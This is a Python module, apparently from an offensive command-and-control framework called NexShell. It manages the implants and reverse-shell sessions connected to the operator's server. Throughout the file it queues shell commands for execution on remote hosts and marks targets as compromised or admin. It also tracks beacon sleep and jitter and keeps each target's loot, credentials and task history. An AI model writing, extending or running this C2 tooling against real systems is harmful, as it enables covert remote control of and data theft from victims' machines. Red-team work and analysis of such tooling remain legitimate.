#!/usr/bin/env python3
"""
NexShell v3 — Agent Manager  (c2/agents/manager.py)

Central registry for all connected C2 agents. Bridges v2 socket sessions,
HTTP tunnel sessions and WebSocket implants onto one operator-facing model.

Design notes
------------
* Persistence never deletes rows. ``c2_tasks`` and ``c2_credentials`` are
  children of ``c2_agents`` with ``ON DELETE`` rules, so a REPLACE-style write
  would silently wipe an agent's task history on every beacon. The upsert in
  :meth:`AgentManager._persist_agent` mutates the existing row instead.
* ``task_result`` is scoped by ``(task_id, agent_id)`` so one implant can never
  overwrite or clear another implant's results.
* Waiting for a beacon result is event driven — the beacon handler wakes the
  waiter instead of the caller burning a thread on a polling loop.
"""

import json
import logging
import threading
import time
import uuid
from datetime import datetime
from typing import Any, Dict, List, Optional

from c2 import agent_keys
from c2 import loop as _loop
from c2.redact import public_metadata
from core.timeutil import utcnow

logger = logging.getLogger('nexshell.c2.agents')


# ══════════════════════════════════════════════════════════════════════════════
#  Beacon payload helpers
# ══════════════════════════════════════════════════════════════════════════════

def _beacon_updates(beacon_data: dict) -> dict:
    """Drop omitted identity defaults so a partial beacon cannot erase a target."""
    updates = dict(beacon_data)
    for key in ('hostname', 'ip', 'user', 'os_version', 'arch'):
        if not str(updates.get(key) or '').strip():
            updates.pop(key, None)
    if str(updates.get('os') or '').lower() in ('', 'unknown'):
        updates.pop('os', None)
    return updates


def _merge_beacon_metadata(existing: dict, update: dict) -> dict:
    """Merge beacon metadata without dropping previously discovered services."""
    merged = dict(existing)
    previous_services = existing.get('services')
    merged.update(update)

    if not isinstance(previous_services, list):
        return merged
    reported = update.get('services')
    if not isinstance(reported, list):
        merged['services'] = previous_services
        return merged

    services = {}
    order = []
    for service in list(previous_services) + list(reported):
        if not isinstance(service, dict):
            continue
        key = (service.get('port'),
               service.get('protocol', 'tcp') or 'tcp')
        if key in services:
            services[key].update(service)
        else:
            services[key] = dict(service)
            order.append(key)
    if order:
        merged['services'] = [services[key] for key in order]
    elif previous_services:
        merged['services'] = previous_services
    return merged


def _as_int(value, default=None) -> Optional[int]:
    try:
        return int(value)
    except (TypeError, ValueError):
        return default


# ══════════════════════════════════════════════════════════════════════════════
#  ManagedAgent — wraps any connected agent session
# ══════════════════════════════════════════════════════════════════════════════

class ManagedAgent:
    """
    Represents one connected agent with full lifecycle tracking.

    Works with v2 reverse-shell sessions (socket based), HTTP tunnel
    ``AgentSession`` objects and WebSocket implants.
    """

    STATUS_ACTIVE   = 'active'
    STATUS_SLEEPING = 'sleeping'
    STATUS_DEAD     = 'dead'

    ICON_DEFAULT     = 'default'
    ICON_SCANNED     = 'scanned'
    ICON_COMPROMISED = 'compromised'
    ICON_ADMIN       = 'admin'
    ICON_STATES      = (ICON_DEFAULT, ICON_SCANNED, ICON_COMPROMISED, ICON_ADMIN)

    DEFAULT_SLEEP  = 10
    DEFAULT_JITTER = 20

    def __init__(self, agent_id: str, session=None, metadata: dict = None):
        self.id           = agent_id
        self.session      = session          # underlying transport session
        self.status       = self.STATUS_ACTIVE
        self.icon_state   = self.ICON_DEFAULT
        self.icon_file    = 'unknown-icon.png'
        self.first_seen   = utcnow().isoformat()
        self.last_seen    = self.first_seen
        self.beacon_count = 0
        self.task_queue: List[dict] = []     # pending tasks
        self._lock        = threading.Lock()
        self._waiters: Dict[str, threading.Event] = {}
        self.metadata     = metadata or {}
        self.manager      = None             # linked AgentManager reference

        # Extract info from session if available
        self._hostname   = ''
        self._ip         = ''
        self._username   = ''
        self._os_type    = 'unknown'
        self._os_version = ''
        self._arch       = ''
        self._integrity  = 'medium'

        if session:
            self._extract_session_info(session)

    # ── Identity ──────────────────────────────────────────────────────────────

    @property
    def host(self) -> str:
        """Best known address — used by plugins that read ``session.host``."""
        return self._ip or self._hostname

    @property
    def hostname(self) -> str:
        return self._hostname

    def _extract_session_info(self, session):
        """Extract agent info from different session types."""
        # HTTP AgentSession (modules/transport/http_tunnel.py)
        self._hostname   = getattr(session, 'hostname',   '') or ''
        self._ip         = getattr(session, 'peer_ip',    '') or getattr(session, 'ip', '') or ''
        self._username   = getattr(session, 'username',   '') or getattr(session, 'user', '') or ''
        self._os_type    = getattr(session, 'os_type',    '') or getattr(session, 'os', 'unknown')
        self._os_version = getattr(session, 'os_version', '') or ''
        self._arch       = getattr(session, 'arch',       '') or ''
        # v2 session attributes
        if hasattr(session, 'is_root') and session.is_root:
            self._integrity = 'system' if self._os_type == 'linux' else 'high'
        self._refresh_icon_state()

    # ── Presentation state ────────────────────────────────────────────────────

    def _os_icon(self) -> str:
        """Map OS type + version onto a display icon file name."""
        os_type = str(self._os_type).lower()
        os_ver = str(self._os_version).lower()

        if 'windows' in os_type:
            if '11' in os_ver:
                return 'win11-icon.png'
            parts = os_ver.split('.')
            if len(parts) >= 3 and parts[0] == '10':
                build = _as_int(parts[2])
                if build is not None and build >= 22000:
                    return 'win11-icon.png'
            if '10' in os_ver or '6.3' in os_ver or '6.2' in os_ver:
                return 'win10-8-icon.png'
            if '6.1' in os_ver or '6.0' in os_ver or '7' in os_ver:
                return 'win7-vista-icon.png'
            if '5.1' in os_ver or 'xp' in os_ver:
                return 'winxp-icon.png'
            return 'win10-8-icon.png'
        if 'linux' in os_type:
            return 'linux-icon.png'
        if 'darwin' in os_type or 'macos' in os_type:
            return 'macos-icon.png'
        return 'unknown-icon.png'

    def _refresh_icon_state(self):
        """Derive the logical icon state and its display icon file.

        ``icon_state`` is a logical value (default/scanned/compromised/admin)
        shared by the API, the dashboard and the TUI. The OS icon file is kept
        separately in ``icon_file`` so presentation never overwrites state.
        """
        self.icon_file = self._os_icon()
        explicit = str(self.metadata.get('icon_state') or '').lower()

        if explicit in (self.ICON_ADMIN, self.ICON_COMPROMISED):
            state = explicit
        elif self.metadata.get('admin') or self._integrity in ('high', 'system'):
            state = self.ICON_ADMIN
        elif self.metadata.get('compromised'):
            state = self.ICON_COMPROMISED
        elif explicit == self.ICON_SCANNED or self.metadata.get('scanned'):
            state = self.ICON_SCANNED
        else:
            state = self.ICON_DEFAULT
        self.icon_state = state

    def mark_scanned(self):
        self.metadata['scanned'] = True
        self._refresh_icon_state()

    def mark_compromised(self):
        self.metadata['compromised'] = True
        self._refresh_icon_state()

    def set_icon_state(self, state: str) -> str:
        """Apply an operator-selected logical icon state."""
        state = str(state or '').lower()
        if state not in self.ICON_STATES:
            raise ValueError(f"icon_state must be one of {self.ICON_STATES}")
        self.metadata['icon_state'] = state
        if state == self.ICON_COMPROMISED:
            self.metadata['compromised'] = True
        elif state == self.ICON_ADMIN:
            self.metadata['admin'] = True
        elif state == self.ICON_SCANNED:
            self.metadata['scanned'] = True
        elif state == self.ICON_DEFAULT:
            for flag in ('scanned', 'compromised', 'admin'):
                self.metadata.pop(flag, None)
        self._refresh_icon_state()
        return self.icon_state

    # ── Beaconing parameters ──────────────────────────────────────────────────

    @property
    def sleep(self) -> int:
        return _as_int(self.metadata.get('sleep'), self.DEFAULT_SLEEP)

    @property
    def jitter(self) -> int:
        return _as_int(self.metadata.get('jitter'), self.DEFAULT_JITTER)

    def dead_after_seconds(self) -> int:
        """Missed-beacon threshold: five beacon cycles, 120s floor."""
        return max(120, int(self.sleep) * 5)

    # ── Task execution ────────────────────────────────────────────────────────

    def exec(self, cmd: str, timeout: int = 15, value: bool = True,
             raw: bool = False, **kwargs) -> str:
        """
        Execute a command on the agent and return its output.

        Socket sessions are executed directly. Beacon-only agents are queued and
        the caller is woken by the beacon handler that records the result; the
        effective timeout is never shorter than two beacon cycles, otherwise a
        plugin would time out on a healthy agent that simply has not checked in
        yet.
        """
        if self.session and hasattr(self.session, 'exec'):
            try:
                res = self.session.exec(cmd, timeout=timeout)
                if isinstance(res, bytes):
                    return res.decode(errors='replace')
                return str(res)
            except Exception as exc:
                return f"[!] Session execution failed: {exc}"

        if not self.manager:
            return "[!] Agent manager not linked to agent session"

        timeout = max(int(timeout or 0), int(self.sleep) * 2 + 5)

        task_id = self.manager.send_task(self.id, cmd, task_type='shell',
                                         operator='plugin')
        if not task_id:
            return "[!] Failed to queue task"

        event = threading.Event()
        with self._lock:
            self._waiters[task_id] = event

        try:
            deadline = time.monotonic() + max(1, timeout)
            while True:
                remaining = deadline - time.monotonic()
                if remaining <= 0:
                    break
                event.wait(min(0.25, remaining))
                status, output = self.manager.task_status(task_id, self.id)
                if status in ('done', 'failed'):
                    return output
                if event.is_set():
                    continue
        finally:
            with self._lock:
                self._waiters.pop(task_id, None)

        self.manager.mark_task_timeout(task_id, self.id)
        return f"[!] Command timed out waiting for beacon after {timeout} seconds"

    def _notify_result(self, task_id: str) -> None:
        """Wake a caller blocked in :meth:`exec`."""
        with self._lock:
            event = self._waiters.get(task_id)
        if event is not None:
            event.set()

    def touch(self):
        """Update last_seen on beacon."""
        self.last_seen = utcnow().isoformat()
        self.beacon_count += 1

    def enqueue_task(self, task: dict) -> str:
        """Add a task to this agent's queue."""
        with self._lock:
            self.task_queue.append(task)
        return task['id']

    def pop_task(self) -> Optional[dict]:
        """Get next pending task (FIFO)."""
        with self._lock:
            if self.task_queue:
                return self.task_queue.pop(0)
        return None

    def pending_count(self) -> int:
        with self._lock:
            return len(self.task_queue)

    # ── Serialisation ─────────────────────────────────────────────────────────

    def to_dict(self) -> dict:
        return {
            'id':           self.id,
            'hostname':     self._hostname,
            'ip_address':   self._ip,
            'username':     self._username,
            'os_type':      self._os_type,
            'os_version':   self._os_version,
            'arch':         self._arch,
            'integrity':    self._integrity,
            'icon_state':   self.icon_state,
            'icon_file':    self.icon_file,
            'status':       self.status,
            'first_seen':   self.first_seen,
            'last_seen':    self.last_seen,
            'beacon_count': self.beacon_count,
            'pending_tasks': self.pending_count(),
            'sleep':        self.sleep,
            'jitter':       self.jitter,
            'tags':         list(self.metadata.get('tags', []) or []),
            # Transport/identity telemetry used by the security posture view.
            'auth_mode':     str(self.metadata.get('auth_mode') or ''),
            'build_id':      str(self.metadata.get('build_id') or ''),
            'last_sequence': self.metadata.get('last_sequence'),
            # Agent-reported metadata is untrusted: redact before serialising.
            'metadata':     public_metadata(self.metadata),
        }


# ══════════════════════════════════════════════════════════════════════════════
#  AgentManager — central registry
# ══════════════════════════════════════════════════════════════════════════════

class AgentManager:
    """
    Central registry for all connected agents.
    Wires into the EventBus for real-time updates and persists agent/task
    records to SQLite through NexDB.
    """

    HEALTH_INTERVAL = 30          # seconds between health sweeps
    EVENT_LOG_SOURCE = 'agent_manager'
    #: Events visible live but not duplicated into the persistent log.
    TRANSIENT_EVENTS = frozenset({'task.queued', 'agent.beacon'})

    def __init__(self, db=None, audit=None):
        self.db: Dict[str, ManagedAgent] = {}   # in-memory registry  (id → agent)
        self._nex_db    = db                      # NexDB instance
        self._lock      = threading.RLock()
        self._ws_clients: Dict[str, Any] = {}    # GUI WebSocket connections
        self._by_external: Dict[str, str] = {}   # external_id → agent_id
        # Revoked identities, replay counters and shared-key telemetry are kept
        # in memory and mirrored to the DB where it matters. AuditTrail is
        # injected by the server (None for CLI/unit use).
        self._revoked: set = set()
        self._last_sequence: Dict[str, int] = {}
        self._root_key_uses = 0
        self._root_key_agents: set = set()
        self.audit = audit
        self.load_revocations()
        self._wire_event_bus()
        self._start_health_monitor()

    # ── Beacon key policy ─────────────────────────────────────────────────────

    def is_revoked(self, external_id: str) -> bool:
        """True when the operator revoked this agent identity."""
        if not external_id:
            return False
        with self._lock:
            return str(external_id) in self._revoked

    def revoke(self, external_id: str, operator: str = '') -> None:
        """Revoke an agent: its derived key is refused from now on."""
        if not external_id:
            return
        with self._lock:
            self._revoked.add(str(external_id))
        if self._nex_db is not None:
            self._nex_db._execute(
                "INSERT OR IGNORE INTO c2_revocations (external_id, operator) "
                "VALUES (?, ?)", (str(external_id), str(operator or ''))
            )
        # Drop any live registration so the UI stops offering it.
        with self._lock:
            agent_id = self._by_external.get(str(external_id))
            agent = self.db.pop(agent_id, None) if agent_id else None
            if agent_id and self._by_external.get(str(external_id)) == agent_id:
                self._by_external.pop(str(external_id), None)
        if agent is not None:
            self._broadcast({'type': 'agent.revoked', 'agent_id': agent.id})
        self._audit_event('agent.revoked', agent_id=str(external_id),
                          operator=operator,
                          message=f"Agent {external_id} revoked")

    def load_revocations(self) -> int:
        """Restore the revocation set from the database."""
        if self._nex_db is None:
            return 0
        try:
            rows = self._nex_fetchall("SELECT external_id FROM c2_revocations")
        except Exception:
            return 0
        with self._lock:
            for row in rows:
                self._revoked.add(str(row['external_id']))
        return len(rows)

    def note_root_key_use(self, external_id: str) -> int:
        """Count a beacon that authenticated with the legacy shared key."""
        with self._lock:
            self._root_key_uses += 1
            count = self._root_key_uses
            first = external_id not in self._root_key_agents
            self._root_key_agents.add(str(external_id))
        if first:
            logger.warning(
                "[AgentManager] Agent %s authenticated with the shared root key; "
                "issue a per-agent key (POST /api/v1/agents/enroll) and set "
                "NEXSHELL_AGENT_KEY_STRICT=1 to disable the fallback",
                external_id,
            )
        return count

    @property
    def root_key_uses(self) -> int:
        with self._lock:
            return self._root_key_uses

    def accept_sequence(self, external_id: str, sequence) -> bool:
        """Enforce the beacon replay window for one agent identity."""
        if sequence is None:
            return True
        with self._lock:
            last = self._last_sequence.get(str(external_id))
            if not agent_keys.sequence_acceptable(sequence, last):
                logger.warning(
                    "[AgentManager] Rejected replayed beacon for %s "
                    "(seq=%s, last=%s)", external_id, sequence, last,
                )
                return False
            if last is None or sequence > last:
                self._last_sequence[str(external_id)] = sequence
                agent_id = self._by_external.get(str(external_id))
                agent = self.db.get(agent_id) if agent_id else None
                if agent is not None:
                    agent.metadata['last_sequence'] = sequence
        return True

    # ── Audit helper ──────────────────────────────────────────────────────────

    def _audit_event(self, event_type: str, agent_id: str = '',
                     operator: str = '', message: str = '',
                     severity: str = 'info', data: Optional[dict] = None):
        """Append to the tamper-evident chain (no-op when unavailable)."""
        if self.audit is None:
            return None
        return self.audit.append(
            event_type, source=self.EVENT_LOG_SOURCE, agent_id=agent_id,
            operator=operator, severity=severity, message=message,
            data=data or {},
        )

    # ── Event Bus Integration ─────────────────────────────────────────────────

    def _wire_event_bus(self):
        """Subscribe to v2 session events to auto-register agents."""
        try:
            from core.event_bus import bus, Events
            self._bus = bus
            bus.on(Events.SESSION_CONNECTED,    self._on_session_connect)
            bus.on(Events.SESSION_DISCONNECTED, self._on_session_disconnect)
            bus.on(Events.SESSION_KILLED,       self._on_session_disconnect)
            self._bus_events = (Events.SESSION_CONNECTED,
                                Events.SESSION_DISCONNECTED,
                                Events.SESSION_KILLED)
            logger.info("[AgentManager] Wired to v2 EventBus")
        except Exception as exc:
            self._bus = None
            logger.debug("[AgentManager] EventBus not available: %s", exc)

    def _unwire_event_bus(self):
        """Detach from the EventBus so a retired manager cannot keep running."""
        bus = getattr(self, '_bus', None)
        if bus is None:
            return
        for name in getattr(self, '_bus_events', ()):
            try:
                bus.off(name, self._on_session_connect)
                bus.off(name, self._on_session_disconnect)
            except Exception:
                pass
        self._bus = None

    def _on_session_connect(self, event):
        """Auto-register a v2 session as a C2 agent."""
        session_id = event.data.get('session_id')
        session    = event.data.get('session')
        host       = event.data.get('host', '')

        agent_id = str(uuid.uuid4())[:8]
        agent    = ManagedAgent(agent_id, session=session,
                                metadata={'session_id': session_id, 'host': host})
        self.register(agent)
        logger.info("[AgentManager] Auto-registered agent %s from session %s",
                    agent_id, session_id)

    def _on_session_disconnect(self, event):
        """Mark agent as dead when session disconnects."""
        session_id = event.data.get('session_id')
        with self._lock:
            for agent in self.db.values():
                if agent.metadata.get('session_id') == session_id:
                    agent.status = ManagedAgent.STATUS_DEAD
                    self._persist_agent(agent)
                    break

    # ── Registration ──────────────────────────────────────────────────────────

    def register(self, agent: ManagedAgent) -> str:
        """Register a new agent."""
        agent.manager = self
        with self._lock:
            self.db[agent.id] = agent
            external_id = str(agent.metadata.get('external_id') or '')
            if external_id:
                self._by_external[external_id] = agent.id

        self._persist_agent(agent)
        self._broadcast({'type': 'agent.registered', 'agent': agent.to_dict()})
        self._emit('agent.registered', agent_id=agent.id,
                   message=f"Agent {agent.id} registered "
                           f"({agent.hostname or agent._ip or 'no host'} / "
                           f"{agent._os_type})")

        logger.info("[AgentManager] Registered: %s (%s / %s)",
                    agent.id, agent._ip, agent._os_type)
        return agent.id

    def register_from_beacon(self, beacon_data: dict,
                             transport_session=None) -> ManagedAgent:
        """Register or update an agent from HTTP/WebSocket beacon data.

        Serialised on the registry lock: two concurrent beacons from the same
        new implant must not race into creating duplicate agent records (the
        ``external_id`` column is UNIQUE and a second INSERT would fail).
        """
        if self.is_revoked(str(beacon_data.get('agent_id') or '')):
            raise PermissionError("Agent revoked")
        with self._lock:
            return self._register_from_beacon(beacon_data, transport_session)

    def _register_from_beacon(self, beacon_data: dict,
                              transport_session=None) -> ManagedAgent:
        external_id = str(beacon_data.get('agent_id') or '')
        updates = _beacon_updates(beacon_data)

        # Fast path: index lookup instead of scanning the registry.
        existing_id = None
        if external_id:
            with self._lock:
                existing_id = self._by_external.get(external_id)
        if existing_id:
            agent = self.get(existing_id)
            if agent is not None:
                agent.touch()
                agent.metadata = _merge_beacon_metadata(agent.metadata, updates)
                # Identity/transport telemetry drives the posture view.
                for key in ('auth_mode', 'build_id'):
                    if updates.get(key):
                        agent.metadata[key] = str(updates[key])[:64]
                agent._hostname   = updates.get('hostname', agent._hostname)
                agent._ip         = updates.get('ip', agent._ip)
                agent._username   = updates.get('user', agent._username)
                agent._os_type    = str(updates.get('os', agent._os_type)).lower()
                agent._os_version = updates.get('os_version', agent._os_version)
                agent._arch       = updates.get('arch', agent._arch)
                agent._integrity  = str(
                    updates.get('integrity', agent._integrity)
                ).lower()
                agent._refresh_icon_state()
                self._persist_agent(agent)
                self._broadcast({'type': 'agent.beacon', 'agent': agent.to_dict()})
                return agent

        # New agent. It may still be one this server persisted before a
        # restart: the registry is in memory, so the first beacon after boot
        # finds no match. Reusing the stored id keeps the target's loot,
        # credentials and task history attached to the same record; minting a
        # fresh id instead makes the write collide on the UNIQUE external_id
        # column, which leaves a stale row plus an unpersisted live one.
        stored = self._persisted_agent_row(external_id)
        agent_id = str(stored.get('id') or '') or str(uuid.uuid4())[:8]
        metadata = dict(updates)
        if external_id:
            metadata['external_id'] = external_id

        agent = ManagedAgent(agent_id, session=transport_session,
                             metadata=metadata)
        agent.manager = self
        if stored:
            # Keep the original enrolment time and beacon count so the target
            # does not appear to have been first seen after the restart.
            agent.first_seen = str(stored.get('first_seen') or agent.first_seen)
            agent.beacon_count = _as_int(stored.get('beacon_count'), 0) or 0
        # Override with beacon data
        agent._hostname   = updates.get('hostname', '')
        agent._ip         = updates.get('ip', '')
        agent._username   = updates.get('user', '')
        agent._os_type    = str(updates.get('os', 'unknown')).lower()
        agent._os_version = updates.get('os_version', '')
        agent._arch       = updates.get('arch', '')
        agent._integrity  = str(updates.get('integrity', 'medium')).lower()
        agent._refresh_icon_state()

        self.register(agent)
        return agent

    def _persisted_agent_row(self, external_id: str) -> dict:
        """Return the stored row for a beacon identity, or ``{}``.

        ``c2_agents.external_id`` is UNIQUE, so an implant that beacons after a
        server restart must be re-attached to its existing row rather than
        registered as a new target.
        """
        if not external_id:
            return {}
        try:
            rows = self._nex_fetchall(
                "SELECT id, first_seen, beacon_count FROM c2_agents "
                "WHERE external_id=?", (str(external_id),),
            )
        except Exception:
            return {}
        for row in rows or []:
            record = dict(row)
            if str(record.get('id') or ''):
                return record
        return {}

    def unregister(self, agent_id: str):
        """Remove agent from registry."""
        with self._lock:
            agent = self.db.pop(agent_id, None)
            if agent is not None:
                external_id = str(agent.metadata.get('external_id') or '')
                if self._by_external.get(external_id) == agent_id:
                    self._by_external.pop(external_id, None)
        if agent:
            self._broadcast({'type': 'agent.disconnected', 'agent_id': agent_id})
            self._emit('agent.removed', agent_id=agent_id,
                       message=f"Agent {agent_id} removed by operator")

    # ── Task Management ───────────────────────────────────────────────────────

    def send_task(self, agent_id: str, command: str,
                  task_type: str = 'shell', operator: str = 'operator',
                  priority: int = 5) -> Optional[str]:
        """Queue a task for an agent. Returns task_id or None."""
        agent = self.get(agent_id)
        if not agent:
            return None

        task = self._build_task(agent_id, command, task_type, operator,
                                priority, status='pending')
        agent.enqueue_task(task)
        self._persist_task(task)
        self._emit('task.queued', agent_id=agent_id, severity='info',
                   message=f"Task {task['id']} queued ({task_type}): "
                           f"{command[:80]}",
                   data={'task_id': task['id'], 'command': command,
                         'task_type': task_type})
        self._broadcast({'type': 'task.queued', 'task': task})
        return task['id']

    def create_task_record(self, agent_id: str, command: str,
                           task_type: str = 'plugin',
                           operator: str = 'operator',
                           priority: int = 5,
                           status: str = 'running') -> str:
        """Create a task row for server-side work (e.g. plugin execution).

        Plugin tasks run on the C2 side but must still be visible in the task
        queue and be pollable through ``/agents/{id}/tasks/{task_id}``.
        """
        task = self._build_task(agent_id, command, task_type, operator,
                                priority, status=status)
        self._persist_task(task)
        self._broadcast({'type': 'task.queued', 'task': task})
        return task['id']

    def task_result(self, agent_id: str, task_id: str, output: str,
                    status: str = 'done') -> bool:
        """Record task output from an agent beacon.

        The update is scoped to ``(task_id, agent_id)`` so an implant can only
        write results for its own tasks. Returns True when a row was updated.
        """
        if not task_id:
            return False
        status = str(status or 'done').lower()
        if status not in ('pending', 'sent', 'running', 'done', 'failed', 'timeout'):
            status = 'done'

        updated = self._nex_write("""
            UPDATE c2_tasks SET output=?, status=?, finished_at=?
            WHERE id=? AND agent_id=?
        """, (str(output or '')[:50000], status,
              utcnow().isoformat(), task_id, agent_id))
        if not updated:
            logger.warning(
                "[AgentManager] Task %s does not belong to agent %s — result dropped",
                task_id, agent_id,
            )
            return False

        agent = self.get(agent_id)
        if agent is not None:
            agent._notify_result(task_id)

        self._broadcast({
            'type':     'task.result',
            'task_id':  task_id,
            'agent_id': agent_id,
            'status':   status,
            'output':   str(output or '')[:2000],
        })
        self._emit(f'task.{status}', agent_id=agent_id,
                   severity='success' if status == 'done' else 'warning',
                   message=f"Task {task_id} {status}",
                   data={'task_id': task_id, 'status': status,
                         'output_preview': str(output or '')[:500]})
        return True

    def update_task_output(self, agent_id: str, task_id: str, output: str,
                           status: str = 'done') -> bool:
        """Alias used by server-side plugin execution."""
        return self.task_result(agent_id, task_id, output, status)

    def mark_task_timeout(self, task_id: str, agent_id: str) -> None:
        self._nex_write("""
            UPDATE c2_tasks SET status='timeout', finished_at=?
            WHERE id=? AND agent_id=? AND status IN ('pending','sent','running')
        """, (utcnow().isoformat(), task_id, agent_id))

    def task_status(self, task_id: str, agent_id: str):
        """Return ``(status, output)`` for a task, or ``(None, '')``."""
        rows = self._nex_fetchall(
            "SELECT status, output FROM c2_tasks WHERE id=? AND agent_id=?",
            (task_id, agent_id),
        )
        if not rows:
            return None, ''
        row = rows[0]
        return row['status'], row['output'] or ''

    @staticmethod
    def _build_task(agent_id: str, command: str, task_type: str,
                    operator: str, priority: int, status: str) -> dict:
        return {
            'id':         str(uuid.uuid4())[:12],
            'agent_id':   agent_id,
            'command':    command,
            'task_type':  task_type,
            'operator':   operator,
            'priority':   priority,
            'status':     status,
            'created_at': utcnow().isoformat(),
        }

    # ── Queries ───────────────────────────────────────────────────────────────

    def get(self, agent_id: str) -> Optional[ManagedAgent]:
        with self._lock:
            return self.db.get(agent_id)

    def list_all(self, status_filter: Optional[str] = None) -> List[dict]:
        with self._lock:
            agents = list(self.db.values())
        if status_filter:
            agents = [a for a in agents if a.status == status_filter]
        return [a.to_dict() for a in agents]

    def active_count(self) -> int:
        with self._lock:
            return sum(1 for a in self.db.values()
                       if a.status == ManagedAgent.STATUS_ACTIVE)

    def get_pending_tasks(self, agent_id: str) -> List[dict]:
        """Get all pending tasks for agent (called by beacon handler)."""
        agent = self.get(agent_id)
        if not agent:
            return []
        tasks = []
        while True:
            task = agent.pop_task()
            if not task:
                break
            tasks.append(task)
        for task in tasks:
            self._nex_write(
                "UPDATE c2_tasks SET status='sent', sent_at=? "
                "WHERE id=? AND status='pending'",
                (utcnow().isoformat(), task['id']),
            )
        return tasks

    # ── GUI WebSocket Broadcast ───────────────────────────────────────────────

    def gui_clients_snapshot(self) -> List[Any]:
        with self._lock:
            return list(self._ws_clients.values())

    def drop_all_clients(self) -> None:
        with self._lock:
            self._ws_clients.clear()

    def forget_all(self) -> None:
        """Forget every agent registration (kill switch / full reset)."""
        with self._lock:
            self.db.clear()
            self._by_external.clear()

    def add_gui_client(self, client_id: str, ws):
        with self._lock:
            self._ws_clients[client_id] = ws
        logger.debug("[AgentManager] GUI client connected: %s", client_id)

    def remove_gui_client(self, client_id: str):
        with self._lock:
            self._ws_clients.pop(client_id, None)

    def _broadcast(self, msg: dict):
        """Send a JSON message to every connected GUI client.

        Safe to call from any thread: delivery is marshalled onto the server
        event loop instead of assuming the calling thread owns one.
        """
        with self._lock:
            clients = list(self._ws_clients.items())
        if not clients:
            return
        payload = json.dumps(msg, default=str)
        dead = []
        for cid, ws in clients:
            if hasattr(ws, 'send_text'):
                if not _loop.call_soon_threadsafe(ws.send_text, payload):
                    dead.append(cid)
            elif hasattr(ws, 'send'):
                try:
                    ws.send(payload)
                except Exception:
                    dead.append(cid)
        for cid in dead:
            self.remove_gui_client(cid)

    # ── Event helpers ─────────────────────────────────────────────────────────

    def _emit(self, event_name: str, agent_id: str = '', message: str = '',
              severity: str = 'info', data: Optional[dict] = None):
        """Publish to the EventBus.

        Persistence is handled by the event-log sink (one write path, one row
        per event). Emission is synchronous so the row exists before the HTTP
        response returns — the Activity view is never "one event behind".

        Queue transitions are skipped by the sink: the queue is already mirrored
        in ``c2_tasks`` and pushed live over the WebSocket.
        """
        payload = {
            'agent_id': agent_id,
            'severity': severity,
            'message':  message,
            'source':   self.EVENT_LOG_SOURCE,
        }
        if data:
            payload.update(data)
        try:
            from core.event_bus import bus
            bus.emit(event_name, sync=True, **payload)
        except Exception:
            pass

    # ── NexDB Helpers ─────────────────────────────────────────────────────────

    def _nex_write(self, sql: str, params: tuple = ()) -> int:
        """Execute a write query and return the affected row count."""
        if not self._nex_db:
            return 0
        try:
            with self._nex_db._lock:
                conn = self._nex_db._conn()
                cur = conn.execute(sql, params)
                conn.commit()
                return cur.rowcount if cur.rowcount is not None else 0
        except Exception as exc:
            logger.error("[AgentManager] DB write error: %s", exc)
            return 0

    def _nex_exec(self, sql: str, params: tuple = ()):
        """Backwards-compatible alias for :meth:`_nex_write`."""
        return self._nex_write(sql, params)

    def _nex_fetchall(self, sql: str, params: tuple = ()):
        if not self._nex_db:
            return []
        try:
            import sqlite3
            conn = self._nex_db._conn()
            conn.row_factory = sqlite3.Row
            return conn.execute(sql, params).fetchall()
        except Exception as exc:
            logger.error("[AgentManager] DB read error: %s", exc)
            return []

    # ── Persistence ───────────────────────────────────────────────────────────

    def _persist_agent(self, agent: ManagedAgent):
        """Save agent to the ``c2_agents`` table without destroying children.

        ``INSERT OR REPLACE`` used to delete the row (and, through
        ``ON DELETE CASCADE``/``SET NULL``, the agent's tasks and credential
        links). The conflicting-column upsert only mutates the current row.
        """
        session_id = agent.metadata.get('session_id')
        if not session_id:
            session_id = None
        else:
            session_id = _as_int(session_id)

        self._nex_write("""
            INSERT INTO c2_agents
            (id, session_id, external_id, hostname, ip_address, username,
             os_type, os_version, arch, integrity, icon_state,
             first_seen, last_seen, beacon_count, status, sleep_sec, jitter_pct,
             tags, metadata)
            VALUES (?,?,?,?,?,?,?,?,?,?,?,?,?,?,?,?,?,?,?)
            ON CONFLICT(id) DO UPDATE SET
                session_id   = excluded.session_id,
                external_id  = excluded.external_id,
                hostname     = excluded.hostname,
                ip_address   = excluded.ip_address,
                username     = excluded.username,
                os_type      = excluded.os_type,
                os_version   = excluded.os_version,
                arch         = excluded.arch,
                integrity    = excluded.integrity,
                icon_state   = excluded.icon_state,
                last_seen    = excluded.last_seen,
                beacon_count = excluded.beacon_count,
                status       = excluded.status,
                sleep_sec    = excluded.sleep_sec,
                jitter_pct   = excluded.jitter_pct,
                tags         = excluded.tags,
                metadata     = excluded.metadata
        """, (
            agent.id,
            session_id,
            # external_id is UNIQUE: v2 socket sessions have none, and storing
            # '' for all of them would collide on the second registration.
            agent.metadata.get('external_id') or None,
            agent._hostname, agent._ip, agent._username,
            agent._os_type, agent._os_version, agent._arch,
            agent._integrity, agent.icon_state,
            agent.first_seen, agent.last_seen, agent.beacon_count,
            agent.status, agent.sleep, agent.jitter,
            json.dumps(agent.metadata.get('tags', []) or []),
            json.dumps(agent.metadata, default=str),
        ))

    def _persist_task(self, task: dict):
        """Save task to the ``c2_tasks`` table (idempotent)."""
        self._nex_write("""
            INSERT OR IGNORE INTO c2_tasks
            (id, agent_id, operator, task_type, command, status, priority, created_at)
            VALUES (?,?,?,?,?,?,?,?)
        """, (
            task['id'], task['agent_id'], task.get('operator', 'operator'),
            task.get('task_type', 'shell'), task['command'],
            task.get('status', 'pending'), task.get('priority', 5),
            task.get('created_at', ''),
        ))

    # ── Health Monitor ────────────────────────────────────────────────────────

    def _start_health_monitor(self):
        """Mark agents dead when they miss five consecutive beacon cycles."""
        def _monitor():
            while True:
                time.sleep(self.HEALTH_INTERVAL)
                self.sweep_dead_agents()

        thread = threading.Thread(target=_monitor, daemon=True,
                                  name='nxsh-agent-health')
        thread.start()

    def sweep_dead_agents(self, now: Optional[datetime] = None) -> List[str]:
        """Mark silent agents dead. Returns the ids transitioned this sweep."""
        now = now or utcnow()
        dead: List[str] = []
        with self._lock:
            agents = list(self.db.values())
        for agent in agents:
            if agent.status != ManagedAgent.STATUS_ACTIVE:
                continue
            try:
                last = datetime.fromisoformat(agent.last_seen)
            except Exception:
                continue
            delta = (now - last).total_seconds()
            if delta <= agent.dead_after_seconds():
                continue
            agent.status = ManagedAgent.STATUS_DEAD
            self._persist_agent(agent)
